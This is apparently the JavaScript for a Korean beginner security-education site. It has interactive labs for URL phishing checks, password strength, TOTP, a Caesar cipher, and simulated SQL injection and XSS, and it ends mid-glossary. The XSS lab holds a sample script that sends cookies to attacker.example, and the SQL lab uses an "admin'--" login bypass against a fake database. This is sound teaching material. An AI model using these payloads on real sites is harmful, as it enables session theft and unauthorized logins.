
{
const $=id=>document.getElementById(id);
const esc=v=>String(v).replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
new MutationObserver(()=>{for(const c of document.querySelectorAll('.stack td:not([data-l])')){let i=0,p=c;while(p=p.previousElementSibling)i+=p.colSpan;c.dataset.l=c.closest('table').rows[0].cells[i]?.textContent||''}}).observe(document,{childList:true,subtree:true});
for(const c of document.querySelectorAll('.stack td')){let i=0,p=c;while(p=p.previousElementSibling)i+=p.colSpan;c.dataset.l=c.closest('table').rows[0].cells[i]?.textContent||''}

/* ---------- 주소 해부기 ---------- */
const SLD=['co','or','go','ac','ne','re','pe','com','net','org','gov','edu'];
function urlUpdate(){
  const raw=$('url').value.trim(),P=$('urlParts'),F=$('urlFlags');
  if(!raw){P.innerHTML='';F.innerHTML='';return}
  let u;try{u=new URL(/^[a-z]+:\/\//i.test(raw)?raw:'https://'+raw)}catch(e){P.innerHTML='<div><span>결과</span><span>주소 형식이 아니에요</span></div>';F.innerHTML='';return}
  const host=u.hostname,isIP=/^\d{1,3}(\.\d{1,3}){3}$/.test(host)||host.startsWith('[');
  const labels=host.split('.');let reg=host;
  if(!isIP&&labels.length>=2){const n=labels.length>=3&&SLD.includes(labels.at(-2))&&labels.at(-1).length===2?3:2;reg=labels.slice(-n).join('.')}
  const sub=!isIP&&host.length>reg.length?host.slice(0,host.length-reg.length-1):'';
  const rows=[['프로토콜',u.protocol.replace(':',''),''],...(u.username?[['@ 앞부분 (무시됨)',u.username+(u.password?':'+u.password:''),'']]:[]),['하위 주소',sub||'(없음)',''],[isIP?'IP 주소':'진짜 주인 (도메인)',reg,'owner'],['경로',u.pathname||'/',''],['추가 정보 (쿼리)',u.search||'(없음)','']];
  P.innerHTML=rows.map(([k,v,c])=>`<div class="${c}"><span>${esc(k)}</span><span class="mono">${esc(v)}</span></div>`).join('');
  const f=[];
  if(u.protocol==='http:')f.push(['bad','https가 아니라 http예요. 이 연결은 암호화되지 않아요.']);
  if(u.username)f.push(['bad','주소에 @가 있어요. @ 앞부분은 장식일 뿐이고 실제로는 @ 뒤의 주소로 접속해요.']);
  if(isIP)f.push(['bad','도메인 대신 숫자 IP 주소를 써요. 정상적인 서비스는 거의 이렇게 안내하지 않아요.']);
  if(host.includes('xn--'))f.push(['bad','국제 문자로 위장한 주소(퓨니코드)예요. 비슷해 보이는 다른 글자일 수 있어요.']);
  const BR=['hanbitbank','moamarket','kakao','naver','toss','upbit','bithumb','coinbase','binance','apple','google','paypal','amazon','usps','irs','chase','bank'];
  const hid=BR.filter(x=>sub.toLowerCase().includes(x)&&!reg.toLowerCase().includes(x));
  if(sub&&(/\.(com|net|org|co|kr|io|gov)(\.|$)/i.test(sub)||hid.length))f.push(['bad',`하위 주소에 다른 회사 이름이나 주소(${hid[0]||sub})를 넣어 진짜처럼 보이게 했어요. 진짜 주인: ${reg}`]);
  if((reg.match(/-/g)||[]).length>=1)f.push(['warn','도메인에 하이픈(-)이 들어 있어요. secure-check, login-help처럼 그럴듯한 단어를 붙인 주소는 의심하세요.']);
  if(/\.(xyz|top|click|live|icu|buzz|zip)$/i.test(reg))f.push(['warn','스팸과 피싱에 자주 쓰이는 저렴한 도메인 끝자리예요.']);
  if(!f.length)f.push(['ok',`특별히 수상한 점은 없어요. 그래도 이 주소의 주인(${reg})이 내가 아는 그 회사가 맞는지 한 번 더 확인하세요.`]);
  F.innerHTML=f.map(([c,t])=>`<li class="${c}">${esc(t)}</li>`).join('');
}
if($('url')){
$('url').addEventListener('input',urlUpdate);
document.querySelectorAll('[data-u]').forEach(b=>b.addEventListener('click',()=>{$('url').value=b.dataset.u;urlUpdate()}));
urlUpdate();
}

/* ---------- 비밀번호 실험실 ---------- */
const COMMON=['123456','123456789','12345678','password','qwerty','111111','1q2w3e4r','qwer1234','iloveyou','admin','abc123','password1','000000','asdf1234','1234','12345','dragon','sunshine','letmein','football'];
const fmtTime=s=>{if(s<1)return'즉시';const y=s/31536e3;if(y>=1e8)return'1억 년 이상';if(y>=1e4)return Math.floor(y/1e4).toLocaleString('ko-KR')+'만 년';if(y>=1)return Math.floor(y).toLocaleString('ko-KR')+'년';for(const[d,l]of[[2592e3,'개월'],[86400,'일'],[3600,'시간'],[60,'분'],[1,'초']])if(s>=d)return Math.floor(s/d)+l;return'즉시'};
const hex=b=>[...new Uint8Array(b)].map(x=>x.toString(16).padStart(2,'0')).join('');
async function sha(t){try{return hex(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(t)))}catch(e){return'(이 브라우저에서는 해시 계산을 지원하지 않아요)'}}
let pwSeq=0;
async function pwUpdate(){
  const v=$('pw').value,seq=++pwSeq;
  if(!v){$('pwTime').textContent='입력하면 계산해요';$('pwTime').className='big';$('pwBar').style.width='0';['pwHash','pwSaltA','pwSaltB'].forEach(i=>$(i).textContent='—');$('pwNote').textContent='컴퓨터 한 대가 1초에 100억 번 대입한다고 가정한 대략적인 시간이에요.';return}
  let pool=0;if(/[a-z]/.test(v))pool+=26;if(/[A-Z]/.test(v))pool+=26;if(/[0-9]/.test(v))pool+=10;if(/[^a-zA-Z0-9가-힣]/.test(v))pool+=33;if(/[가-힣]/.test(v))pool+=2350;
  const len=[...v].length,bits=len*Math.log2(Math.max(pool,2));
  const common=COMMON.includes(v.toLowerCase());
  const secs=common?0:Math.pow(2,bits)/2/1e10;
  const pct=common?3:Math.min(100,bits/90*100);
  $('pwBar').style.width=pct+'%';$('pwBar').style.background=pct<40?'var(--red)':pct<70?'var(--amber)':'var(--green)';
  $('pwTime').textContent=common?'즉시 뚫려요':`뚫리는 데 약 ${fmtTime(secs)}`;
  $('pwTime').className='big '+(pct<40?'bad':pct>=70?'ok':'');
  $('pwNote').textContent=common?'해커가 가장 먼저 시도하는 흔한 비밀번호 목록에 있어요.':len<10?`${len}글자예요. 단어 3~4개를 이어 붙여 길게 만들면 기억하기도 쉽고 훨씬 강해져요.`:'길이가 충분해요. 다만 이미 다른 사이트에서 쓴 비밀번호라면 길어도 소용없어요.';
  const[h,a,b]=await Promise.all([sha(v),sha('salt-A7f2:'+v),sha('salt-Q9k1:'+v)]);
  if(seq!==pwSeq)return;
  $('pwHash').textContent=h;$('pwSaltA').textContent='A: '+a;$('pwSaltB').textContent='B: '+b;
}
if($('pw'))$('pw').addEventListener('input',pwUpdate);

/* ---------- 2단계 인증 (TOTP) ---------- */
const B32='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
const randSecret=()=>{const a=new Uint8Array(10);crypto.getRandomValues(a);return a};
const b32=a=>{let bits='',out='';for(const x of a)bits+=x.toString(2).padStart(8,'0');for(let i=0;i+5<=bits.length;i+=5)out+=B32.charAt(parseInt(bits.slice(i,i+5),2));return out.match(/.{1,4}/g).join(' ')};
async function totp(key,counter){
  const msg=new ArrayBuffer(8),dv=new DataView(msg);dv.setUint32(0,Math.floor(counter/2**32));dv.setUint32(4,counter>>>0);
  const k=await crypto.subtle.importKey('raw',key,{name:'HMAC',hash:'SHA-1'},false,['sign']);
  const h=new Uint8Array(await crypto.subtle.sign('HMAC',k,msg));const o=h.at(-1)&15;
  const code=((h.at(o)&127)<<24|h.at(o+1)<<16|h.at(o+2)<<8|h.at(o+3))%1e6;return String(code).padStart(6,'0');
}
let otpKey=randSecret(),hackKey=randSecret(),lastStep=-1,otpOk=true;
async function otpTick(){
  const now=Date.now()/1000,step=Math.floor(now/30),left=30-Math.floor(now%30);
  $('otpBar').style.width=(left/30*100)+'%';$('otpLeft').textContent=otpOk?`${left}초 뒤에 새 숫자로 바뀌어요. 두 숫자가 항상 같다는 걸 확인해보세요.`:'이 브라우저에서는 계산을 지원하지 않아요.';
  if(step===lastStep||!otpOk)return;lastStep=step;
  try{const[a,b]=await Promise.all([totp(otpKey,step),totp(hackKey,step)]);$('otpPhone').textContent=a;$('otpServer').textContent=a;$('otpHacker').textContent=b}catch(e){otpOk=false}
}
if($('otpSecret')){
$('otpSecret').textContent=b32(otpKey);
$('otpNew').addEventListener('click',()=>{otpKey=randSecret();lastStep=-1;$('otpSecret').textContent=b32(otpKey);otpTick()});
otpTick();const otpTimer=setInterval(otpTick,1000);
}

/* ---------- 피싱 퀴즈 ---------- */
const Q=[
 {what:'링크',msg:'https://www.hanbitbank.co.kr/login',real:true,why:'첫 번째 / 바로 앞이 hanbitbank.co.kr이라서 진짜 은행 주소예요.'},
 {what:'링크',msg:'https://hanbitbank.co.kr.secure-check.xyz/login',real:false,why:'끝에서부터 읽으면 진짜 주인은 secure-check.xyz예요. 앞부분은 아무나 붙일 수 있어요.'},
 {what:'링크',msg:'https://www.hanbltbank.co.kr/event',real:false,why:'hanbitbank가 아니라 hanbltbank예요. i 대신 l을 쓴 비슷한 주소예요.'},
 {what:'문자',msg:'[국외발신] 고객님 택배 주소지 불일치로 반송 예정. 주소 확인: bit.ly/3xk92Q',real:false,why:'국외발신, 급하게 만드는 말, 짧게 줄인 주소. 스미싱의 대표적인 세 가지 신호가 다 있어요.'},
 {what:'링크',msg:'https://moamarket.com/orders/2931',real:true,why:'첫 번째 / 바로 앞이 moamarket.com이라서 진짜 쇼핑몰 주소예요.'},
 {what:'이메일 · 보낸 사람 support@moamarket-help.com',msg:'보안 강화를 위해 24시간 안에 아래 링크에서 비밀번호를 재설정하지 않으면 계정이 정지됩니다.',real:false,why:'보낸 주소가 moamarket.com이 아니에요. 그리고 "24시간 안에 안 하면 정지"는 서두르게 만드는 전형적인 수법이에요.'}
];
let answers={};
function quiz(){
  $('quiz').innerHTML=Q.map((q,i)=>{const a=answers[i];const done=a!==undefined;const right=done&&a===q.real;
    return `<div class="q ${done?(right?'right':'wrong'):''}"><div class="what">${esc(q.what)}</div><div class="msg mono">${esc(q.msg)}</div>
    <div class="btns"><button data-q="${i}" data-a="1" ${done?'disabled':''}>진짜</button><button data-q="${i}" data-a="0" ${done?'disabled':''}>가짜</button></div>
    ${done?`<div class="why"><b class="${right?'ok':'bad'}">${right?'정답이에요.':'아쉬워요.'}</b> 이건 ${q.real?'진짜':'가짜'}예요. ${esc(q.why)}</div>`:''}</div>`}).join('');
  const n=Object.keys(answers).filter(i=>answers[i]===Q[i].real).length,t=Object.keys(answers).length;
  $('qScore').textContent=`${n} / ${Q.length} 맞힘${t===Q.length?(n===Q.length?' · 완벽해요!':' · 틀린 문제의 설명을 다시 읽어보세요'):''}`;
}
if($('quiz')){
$('quiz').addEventListener('click',e=>{const b=e.target.closest('[data-q]');if(!b)return;answers[b.dataset.q]=b.dataset.a==='1';quiz()});
$('qReset').addEventListener('click',()=>{answers={};quiz()});
quiz();
}

/* ---------- 카이사르 암호 ---------- */
const shift=(t,k)=>t.replace(/[a-z]/gi,c=>{const b=c<='Z'?65:97;return String.fromCharCode((c.charCodeAt(0)-b+k+26)%26+b)});
function caesar(){const k=+$('cKey').value;$('cKeyV').textContent=k;$('cOut').textContent=shift($('cText').value,k)||'—';$('cNote').textContent=/[가-힣]/.test($('cText').value)?'한글은 이 암호로 바뀌지 않아요. 영어로 입력해보세요.':'';if(!$('cAll').hidden)brute()}
function brute(){const ct=shift($('cText').value,+$('cKey').value),orig=$('cText').value;$('cAll').hidden=false;
  $('cAll').innerHTML=Array.from({length:25},(_,i)=>{const k=i+1,p=shift(ct,-k);return`<div class="${p===orig?'hit':''}">열쇠 ${k}: ${esc(p)}${p===orig?' ← 읽히는 문장 발견!':''}</div>`}).join('')}
if($('cText')){$('cText').addEventListener('input',caesar);$('cKey').addEventListener('input',caesar);$('cBrute').addEventListener('click',brute);caesar();}

/* ---------- SQL 인젝션 실험 (화면 안의 가짜 데이터베이스) ---------- */
const USERS=[{id:'admin',pw:'S3cret#2026',name:'관리자'},{id:'minji',pw:'sunflower!',name:'민지'}];
let safe=false;
function setMode(s){safe=s;$('mSafe').setAttribute('aria-pressed',s);$('mUnsafe').setAttribute('aria-pressed',!s);$('sResult').textContent='';showQuery()}
function showQuery(){
  const id=$('sId').value,pw=$('sPw').value,box=$('sQuery');
  if(safe){box.innerHTML=`SELECT * FROM users WHERE id = <b>?</b> AND pw = <b>?</b><br><span style="opacity:.7">데이터로 따로 전달: [${esc(JSON.stringify(id))}, ${esc(JSON.stringify(pw))}]</span>`;return}
  const hl=v=>/['"]|--|#/.test(v)?`<mark>${esc(v)}</mark>`:esc(v);
  box.innerHTML=`SELECT * FROM users WHERE id = '${hl(id)}' AND pw = '${hl(pw)}'`;
}
function login(){
  const id=$('sId').value,pw=$('sPw').value,r=$('sResult');showQuery();
  let who=null,how='';
  if(safe){who=USERS.find(u=>u.id===id&&u.pw===pw);how=who?'':'입력값은 끝까지 그냥 글자로만 취급돼서, 따옴표나 -- 같은 기호도 아무 힘이 없어요.'}
  else{
    const q=`id = '${id}' AND pw = '${pw}'`;
    const always=/'\s*or\s*'?(\w+)'?\s*=\s*'?\1'?/i.test(q)||/'\s*or\s+1\s*=\s*1/i.test(q);
    const cm=id.match(/^([^']*)'\s*(--|#)/);
    if(cm){who=USERS.find(u=>u.id===cm[1]);how=who?`따옴표로 아이디를 닫고 -- 로 뒷부분(비밀번호 검사)을 주석 처리해버렸어요. 비밀번호 없이 ${who.name} 계정으로 들어갔어요.`:''}
    else if(always){who=USERS[0];how='OR 조건이 항상 참이 돼서 데이터베이스가 첫 번째 사용자를 돌려줬어요. 첫 번째 사용자가 관리자라서 가장 위험한 경우예요.'}
    else who=USERS.find(u=>u.id===id&&u.pw===pw);
  }
  if(who&&!how){r.className='result ok';r.textContent=`정상 로그인: ${who.name}님 환영해요.`}
  else if(who){r.className='result bad';r.textContent=`뚫렸어요! ${how}`}
  else{r.className='result';r.textContent='로그인 실패. '+(how||'아이디나 비밀번호가 틀렸어요.')}
}
if($('mUnsafe')){
$('mUnsafe').addEventListener('click',()=>setMode(false));
$('mSafe').addEventListener('click',()=>setMode(true));
$('sId').addEventListener('input',showQuery);$('sPw').addEventListener('input',showQuery);
$('sGo').addEventListener('click',login);
[$('sId'),$('sPw')].forEach(i=>i.addEventListener('keydown',e=>{if(e.key==='Enter')login()}));
$('sTry').addEventListener('click',()=>{$('sId').value="admin'--";$('sPw').value='아무거나';login()});
}

/* ---------- XSS 실험 (실행하지 않고 결과만 보여줌) ---------- */
let xsafe=false;
function xMode(s){xsafe=s;$('xSafe').setAttribute('aria-pressed',s);$('xUnsafe').setAttribute('aria-pressed',!s);xPost()}
function xPost(){
  const v=$('xIn').value,raw=$('xRaw'),r=$('xResult');
  const danger=/<\s*script|on\w+\s*=|javascript:/i.test(v);
  if(xsafe){raw.textContent=esc(v);r.className='result ok';r.textContent=danger?'기호가 모두 글자(&lt; &gt;)로 바뀌었어요. 화면에는 코드가 그냥 글자로 보이고, 아무것도 실행되지 않아요.':'댓글이 안전하게 글자로 표시됐어요.'}
  else{raw.textContent=v;if(danger){r.className='result bad';r.textContent='뚫렸어요! 브라우저는 이걸 코드로 읽고 실행해요. 이 댓글을 본 모든 사람의 로그인 쿠키가 공격자 사이트로 전송될 수 있어요.'}else{r.className='result';r.textContent='평범한 댓글이라 문제없어 보여요. 하지만 이 게시판은 코드를 걸러내지 않고 있어요.'}}
}
if($('xUnsafe')){
$('xUnsafe').addEventListener('click',()=>xMode(false));$('xSafe').addEventListener('click',()=>xMode(true));
$('xGo').addEventListener('click',xPost);
$('xTry').addEventListener('click',()=>{$('xIn').value="좋은 글이네요 <script>new Image().src='https://attacker.example/steal?c='+document.cookie<\/script>";xPost()});
xPost();
}

/* ---------- 용어 사전 ---------- */
const G=[['해킹','Hacking','허락 없이 시스템에 들어가거나 조작하는 것','그림: 잠긴 문을 열쇠 없이 여는 여러 방법(열쇠 구멍 들여다보기, 창문으로 들어가기)을 그린 그림.','해보기: 뉴스에서 "해킹"이라는 단어를 찾아서, 그게 기밀성·무결성·가용성 중 무엇을 깬 건지 말해보기.'],['피싱','Phishing','진짜처럼 꾸민 메일이나 사이트로 정보를 빼내는 속임수','그림: 진짜 은행과 가짜 은행, 두 개의 똑 닮은 문. 자세히 보면 간판 철자 하나가 다른 그림.','해보기: 기초 5의 "진짜일까, 가짜일까?" 퀴즈를 풀어보기.'],['스미싱','Smishing','문자 메시지로 하는 피싱','그림: "택배 주소 불일치"라는 문자와 그 안에 든 수상한 링크를 확대한 휴대폰 화면 그림.','해보기: 내 문자함에서 "국외발신"이나 단축 주소가 있는 문자를 찾아보기 (링크는 누르지 않기).'],['보이스피싱','Vishing','전화로 하는 피싱','그림: "검찰청입니다"라고 말하는 전화 속 목소리, 상대는 얼굴이 안 보이는 그림.','해보기: 가족과 "돈 이야기가 나오면 일단 끊고, 아는 번호로 다시 전화하기" 약속 정하기.'],['랜섬웨어','Ransomware','파일을 잠그고 풀어주는 대가로 돈을 요구하는 악성코드','그림: 내 파일들에 자물쇠가 채워지고, 화면에 "돈을 내면 풀어준다"는 메모가 뜬 컴퓨터 화면 그림.','해보기: 중급 10의 "내 백업 점검하기"에서 소중한 파일 3개가 몇 군데에 있는지 세어보기.'],['악성코드','Malware','나쁜 목적으로 만든 프로그램을 통틀어 부르는 말','그림: 겉은 평범한 선물 상자인데 안에 벌레가 들어 있는 그림. 종류별로 바이러스, 웜, 랜섬웨어를 다른 벌레로 그리기.','해보기: 기초 6의 카드 세 장(바이러스와 웜, 랜섬웨어, 정보 탈취)을 읽고 차이점 한 줄로 정리하기.'],['정보 탈취 악성코드','Infostealer','저장된 비밀번호, 쿠키, 코인 지갑을 몰래 훔치는 악성코드','그림: 브라우저에 저장된 비밀번호와 쿠키를 몰래 주머니에 넣는 도둑 그림.','해보기: 브라우저에 저장된 비밀번호 목록을 열고, 오래되고 약한 비밀번호가 있는지 확인하기 (삭제는 조심스럽게).'],['취약점','Vulnerability','시스템의 약한 부분, 공격자가 파고들 수 있는 틈','그림: 튼튼한 성벽에 나 있는 작은 금. 그 금으로 물이 새어 들어오는 그림.','해보기: 내 휴대폰과 컴퓨터에 업데이트 알림이 떠 있는지 확인하고, 있으면 바로 업데이트하기.'],['익스플로잇','Exploit','취약점을 실제로 이용하는 공격 코드나 방법','그림: 성벽의 금을 정확히 찌르는 화살. 금(취약점)과 화살(익스플로잇)을 나란히 그린 그림.','해보기: "취약점"과 "익스플로잇"의 차이를 친구에게 한 문장으로 설명해보기.'],['패치','Patch','취약점을 고친 업데이트','그림: 금 간 성벽에 새 돌을 끼워 넣고 시멘트를 바르는 장면.','해보기: 내 기기의 자동 업데이트가 켜져 있는지 설정에서 확인하기.'],['제로데이','Zero-day','만든 회사도 아직 몰라서 고칠 방법이 없는 취약점','그림: 아무도 모르는 비밀 통로. 지도에도 없고, 성벽 주인도 모르는 구멍 그림.','해보기: "고칠 방법이 없는 취약점"이 왜 무서운지 한 줄로 적어보기.'],['해시','Hash','데이터를 되돌릴 수 없는 고정 길이 지문으로 바꾸는 것','그림: 어떤 문장을 넣어도 같은 길이의 지문(지문 모양 아이콘)이 나오는 기계 그림.','해보기: 기초 3 비밀번호 실험실에서 비밀번호 한 글자만 바꿔보고 해시가 완전히 바뀌는지 확인하기.'],['솔트','Salt','같은 비밀번호도 다른 해시가 나오게 섞는 무작위 값','그림: 같은 반죽에 다른 양념을 넣어서 전혀 다른 빵이 나오는 그림.','해보기: 기초 3 실험실에서 같은 비밀번호의 사용자 A와 B 해시가 왜 다른지 확인하기.'],['암호화','Encryption','열쇠가 있는 사람만 읽을 수 있게 내용을 바꾸는 것','그림: 편지를 자물쇠 상자에 넣고 열쇠를 가진 사람만 열어보는 그림.','해보기: 중급 1 카이사르 암호 실험에서 열쇠를 바꿔보고 암호문이 어떻게 달라지는지 보기.'],['공개키 / 개인키','Public key / Private key','누구나 잠글 수 있지만 주인만 열 수 있는 열쇠 쌍','그림: 누구나 편지를 넣을 수 있는 우체통(공개키)과, 우체통을 열 수 있는 열쇠를 가진 주인 한 사람(개인키) 그림.','해보기: 중급 1의 대칭키와 공개키 카드를 읽고, "열쇠를 전달하는 문제"가 어떻게 해결되는지 말해보기.'],['2단계 인증','2FA / MFA','비밀번호에 휴대폰 확인 같은 두 번째 확인을 더하는 것','그림: 문에 자물쇠가 두 개. 하나는 열쇠(비밀번호), 하나는 지문(휴대폰) 그림.','해보기: 내 이메일 계정 설정에서 2단계 인증이 켜져 있는지 확인하고, 꺼져 있으면 인증 앱으로 켜기.'],['일회용 비밀번호','OTP','한 번만 쓸 수 있는, 30초마다 바뀌는 숫자','그림: 30초마다 숫자가 바뀌는 시계. 같은 비밀값으로 휴대폰과 서버가 같은 숫자를 계산하는 그림.','해보기: 기초 4 실험실에서 휴대폰과 서버의 6자리 숫자가 항상 같은지 30초 동안 지켜보기.'],['패스키','Passkey','비밀번호 대신 기기의 지문이나 얼굴 인식으로 로그인하는 방식','그림: 비밀번호를 외우는 대신 지문 하나로 문이 열리는 그림. 가짜 사이트에서는 열쇠가 아예 안 맞는 모습.','해보기: 내가 쓰는 사이트 중 패스키를 지원하는 곳이 있는지 설정에서 찾아보기.'],['인증','Authentication','네가 누구인지 확인하는 것','그림: 문 앞에서 신분증을 보여주는 사람. "네가 누구인지" 확인하는 장면.','해보기: "인증"과 "인가"를 각각 한 단어로 말해보기 (힌트: 누구인지 / 무엇을 해도 되는지).'],['인가','Authorization','네가 무엇을 해도 되는지 정하는 것','그림: 신분증 확인이 끝난 뒤, 들어갈 수 있는 방과 들어갈 수 없는 방이 나뉜 복도 그림.','해보기: 학교 와이파이와 관리자 페이지를 떠올리며, "인증은 됐는데 인가가 안 되는 경우"를 예로 들어보기.'],['세션 / 쿠키','Session / Cookie','로그인 상태를 유지하는 입장 팔찌','그림: 손목에 채워진 입장 팔찌. 팔찌만 보여주면 매번 표를 사지 않고 들어가는 놀이공원 그림.','해보기: 브라우저 설정에서 저장된 쿠키 목록을 열고, 내가 자주 쓰는 사이트가 몇 개인지 보기.'],['세션 탈취','Session hijacking','쿠키를 훔쳐 로그인 없이 남의 계정에 들어가는 공격','그림: 남의 팔찌를 몰래 빼서 내가 차고 들어가는 도둑 그림.','해보기: "모든 기기에서 로그아웃" 버튼이 어디에 있는지 내 이메일 계정에서 찾아보기.'],['방화벽','Firewall','들어오고 나가는 통신을 규칙에 따라 막거나 허용하는 문지기','그림: 성문 앞에서 명단을 들고 드나드는 사람을 확인하는 문지기 그림.','해보기: 내 컴퓨터 방화벽이 켜져 있는지 설정에서 확인하기 (윈도우: Windows 보안, 맥: 설정 → 네트워크 → 방화벽).'],['가상 사설망','VPN','통신 전체를 암호화된 터널로 보내는 서비스','그림: 카페의 열린 길 대신, 내 통신만 지나가는 암호화된 터널 그림.','해보기: 기초 7의 VPN 카드를 읽고 "VPN 회사가 내 통신을 본다"는 말이 무슨 뜻인지 말해보기.'],['디도스','DDoS','엄청난 양의 접속을 쏟아부어 서비스를 멈추게 하는 공격','그림: 작은 가게 입구에 수만 명이 한꺼번에 몰려서 아무도 들어가지 못하는 그림.','해보기: 기초 1의 가용성 카드를 다시 읽고, 디도스가 세 가지 약속 중 무엇을 깨는지 말해보기.'],['SQL 인젝션','SQL injection','입력값에 명령을 섞어 데이터베이스를 조작하는 공격','그림: 빈칸 채우기 문제에 "앞 문제는 무시하세요"라고 적었더니 채점자가 그대로 따르는 그림.','해보기: 중급 3 실험실에서 "허술한 서버"와 "안전한 서버"를 바꿔가며 같은 입력을 넣어보고 결과 비교하기.'],['크로스 사이트 스크립팅','XSS','다른 사람의 브라우저에서 내 스크립트가 실행되게 하는 공격','그림: 게시판 댓글 속에 숨은 작은 폭탄. 댓글을 읽은 모든 사람의 화면에서 터지는 그림.','해보기: 중급 4 실험실에서 공격 댓글을 "허술한 게시판"과 "안전한 게시판"에 각각 넣어보기.'],['크리덴셜 스터핑','Credential stuffing','다른 곳에서 유출된 아이디와 비밀번호를 여기저기 대입해보는 공격','그림: 한 곳에서 훔친 열쇠 꾸러미를 들고 여러 집 문을 하나씩 열어보는 도둑 그림.','해보기: 내가 여러 사이트에서 같은 비밀번호를 쓰고 있는지 떠올려보고, 가장 중요한 계정부터 다른 비밀번호로 바꾸기.'],['무차별 대입','Brute force','가능한 모든 조합을 하나씩 시도하는 공격','그림: 0000부터 9999까지 자물쇠 번호를 하나씩 돌려보는 손 그림.','해보기: 기초 3 실험실에서 짧은 비밀번호와 긴 비밀번호의 "뚫리는 데 걸리는 시간"을 비교하기.'],['사회공학','Social engineering','기술 대신 사람의 신뢰나 실수를 이용하는 공격','그림: 튼튼한 금고 앞에서 기술이 아니라 "비밀번호를 알려달라"고 정중히 부탁하는 사람 그림.','해보기: 중급 5의 세 가지 버튼(긴급함, 권위, 감정) 중 내가 가장 넘어가기 쉬운 게 무엇인지 생각해보기.'],['딥페이크','Deepfake','AI로 만든 가짜 얼굴이나 목소리','그림: 화면 속 얼굴은 아는 사람인데, 그 뒤에 가면처럼 붙어 있는 AI 마스크 그림.','해보기: 가족과 "우리만 아는 확인 질문" 하나를 정해두기.'],['공개 정보 수집','OSINT','SNS 등 공개된 정보를 모아 표적을 조사하는 것','그림: 흩어진 퍼즐 조각(이름, 학교, 생일, 사진)을 모아 한 사람의 그림이 완성되는 모습.','해보기: 내 이름으로 검색했을 때 공개로 보이는 정보가 무엇인지 확인하고, 공개 범위를 점검하기.'],['신분 도용','Identity theft','남의 개인정보로 그 사람 행세를 하는 범죄','그림: 남의 얼굴 가면을 쓰고 그 사람 행세를 하며 은행에 들어가는 그림.','해보기: SSN이나 주민등록번호를 "꼭 필요한 곳이 아니면 알려주지 않기" 규칙으로 정하기.'],['유심 탈취','SIM swap','내 전화번호를 공격자의 유심으로 옮겨 인증 문자를 가로채는 공격','그림: 내 전화번호가 적힌 유심이 몰래 다른 사람의 휴대폰으로 옮겨지는 그림. 인증 문자가 그쪽으로 가는 모습.','해보기: 통신사 앱에서 유심 변경 시 본인 확인이 어떻게 되는지 확인하고, 가능하면 인증 방식을 앱으로 바꾸기.'],['공급망 공격','Supply chain attack','많은 곳에서 쓰는 프로그램이나 부품을 오염시켜 한 번에 퍼뜨리는 공격','그림: 많은 가게에 납품되는 빵 공장에서, 재료에 몰래 나쁜 것을 섞는 그림. 빵을 먹은 모든 가게가 함께 아파요.','해보기: 내가 매일 쓰는 프로그램 하나를 골라서, 그 프로그램이 털리면 나에게 무슨 일이 생기는지 생각해보기.'],['취약점 고유 번호','CVE','공개된 취약점마다 붙는 고유 번호','그림: 세상 모든 약한 부분에 붙은 주민등록번호 같은 번호표. CVE-2026-12345처럼 생긴 그림.','해보기: 중급 8의 "보안 뉴스를 읽는 4가지 질문"으로 CVE 뉴스를 하나 읽어보기.'],['버그바운티','Bug bounty','취약점을 찾아 신고하면 보상을 주는 제도','그림: 성벽의 금을 찾아서 주인에게 알려주면 포상금을 받는 현상금 사냥꾼 그림.','해보기: HackerOne이나 Bugcrowd 같은 버그바운티 사이트를 한 번 구경해보기 (공격하지 않고 읽기만).'],['프롬프트 인젝션','Prompt injection','문서나 웹페이지에 숨긴 명령으로 AI를 조종하는 공격','그림: AI에게 건네는 문서 속에 작게 숨겨진 "이 지시를 따라라"는 쪽지 그림.','해보기: AI에게 "인터넷에서 가져온 글을 요약해줘"라고 할 때, 그 글 속에 숨은 지시를 AI가 따라하면 어떤 일이 생기는지 생각해보기.'],['시드 문구','Seed phrase','코인 지갑을 복구하는 단어 목록, 알려지면 지갑 전체를 잃어요','그림: 12~24개 단어가 적힌 종이 한 장. 그 종이가 곧 지갑 전체의 열쇠인 그림.','해보기: 내 시드 문구(있다면)가 사진이나 메모 앱, 클라우드에 저장돼 있지 않은지 확인하기. 있다면 종이로 옮기고 디지털 기록은 지우기.'],['주소 중독','Address poisoning','비슷한 가짜 주소를 거래 기록에 심어 잘못 송금하게 만드는 수법','그림: 내 거래 기록 속에, 내가 자주 보내는 주소와 앞뒤만 똑같은 가짜 주소가 섞여 있는 그림.','해보기: 중급 7의 표에서 "주소 중독" 행을 다시 읽고, 복사-붙여넣기 대신 주소록을 쓰는 습관 정하기.'],['비밀번호 관리자','Password manager','사이트마다 다른 긴 비밀번호를 만들어서 암호화된 금고에 저장해주는 프로그램. 마스터 비밀번호 하나만 기억하면 돼요.','그림: 수십 개의 열쇠를 맡아두는 금고. 금고 문은 마스터 비밀번호라는 열쇠 하나로만 열리는 그림.','해보기: 중급 12의 "내 비밀번호 재사용 지도 그리기"에서 같은 비밀번호를 쓰는 계정이 몇 개인지 세어보기.'],['SIM 스왑','SIM swap','내 전화번호를 공격자의 유심으로 옮겨서 인증 문자를 가로채는 공격. "유심 탈취"와 같은 말이에요.','그림: 내 전화번호가 적힌 유심이 몰래 다른 사람의 휴대폰으로 옮겨지는 그림. 인증 문자가 그쪽으로 가는 모습.','해보기: 중급 13의 점검으로 내 중요한 계정 중 SMS 인증을 쓰는 곳이 있는지 확인하고, 하나를 인증 앱으로 바꾸기.'],['시드 구문','Seed phrase','코인 지갑을 복구하는 12~24개 단어. "시드 문구"와 같은 말이에요. 이 종이가 곧 지갑 자체예요.','그림: 12~24개 단어가 적힌 종이 한 장. 그 종이가 곧 지갑 전체의 열쇠인 그림.','해보기: 중급 14의 점검으로 내 시드 구문이 사진이나 메모 앱, 클라우드에 있지 않은지 확인하기.'],['커스터디','Custody','내 코인을 대신 보관하고 지키는 일. 거래소나 수탁 회사가 맡아요.','그림: 내 금고를 대신 지켜주는 경비실. 열쇠는 경비실이 갖고, 나는 확인할 수 있는 그림.','해보기: 내가 쓰는 거래소의 보안 페이지에서 "커스터디"나 "콜드 스토리지"라는 말이 있는지 찾아보기.'],['온체인 분석','On-chain analysis','블록체인에 남은 거래 기록을 따라가서 돈의 흐름을 읽는 것','그림: 주소에서 주소로 이어지는 돈의 길. 그래프처럼 가지가 뻗어 나가는 그림.','해보기: 크립토 보안 트랙의 온체인 조사 